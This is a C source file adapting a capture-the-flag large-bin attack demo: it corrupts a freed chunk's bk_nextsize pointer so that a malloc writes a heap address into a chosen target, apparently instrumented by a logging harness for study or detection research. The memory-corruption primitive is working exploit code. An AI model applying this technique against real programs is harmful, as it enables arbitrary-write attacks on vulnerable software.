/* large_bin_attack, adapted from
 * CTF-All-In-One/src/others/3.1.6_heap_exploit/large_bin_attack.c
 * The overwritten target is placed on a private page. */
#include "staged.h"

int main(int argc, char **argv) {
    const char *out = argc > 1 ? argv[1] : "/tmp/staged_addrs.txt";
    staged_begin(out);

    size_t *tpage = mmap(NULL, 1 << 12, PROT_READ | PROT_WRITE,
                         MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    *tpage = 0;
    size_t *tv = tpage + 0x20;  /* keep target-0x20 inside the mapped page */

    size_t *p1 = malloc(0x428);
    size_t *g1 = malloc(0x18);
    size_t *p2 = malloc(0x418);
    size_t *g2 = malloc(0x18);
    (void)g1; (void)g2;

    free(p1);
    size_t *g3 = malloc(0x438);   /* move p1 into large bin */
    (void)g3;
    free(p2);                     /* p2 in unsorted bin */

    staged_addr("chunk0", p1);
    staged_addr("chunk1", p2);
    staged_addr("target", tv);
    staged_addr("bin", (void *)main);
    staged_ready();

    if (argc > 2) staged_wait_go(argv[2]); else staged_wait_flush();
    p1[3] = (size_t)(tv - 4);     /* corrupt bk_nextsize */
    fprintf(stderr,"tv=%p p2hdr=%p bk_next=%p\n",(void*)tv,(void*)(p2-2),(void*)p1[3]);
    size_t *g4 = malloc(0x438);   /* trigger large-bin insertion */
    (void)g4;
    fprintf(stderr, "trigger done: target=%p expect=%p\n", (void *)*tv, (void*)(p2-2));

    void *ptrs[] = {tv, p1, p2};
    staged_use(ptrs, 3, 3);
    sleep(30);
    return 0;
}
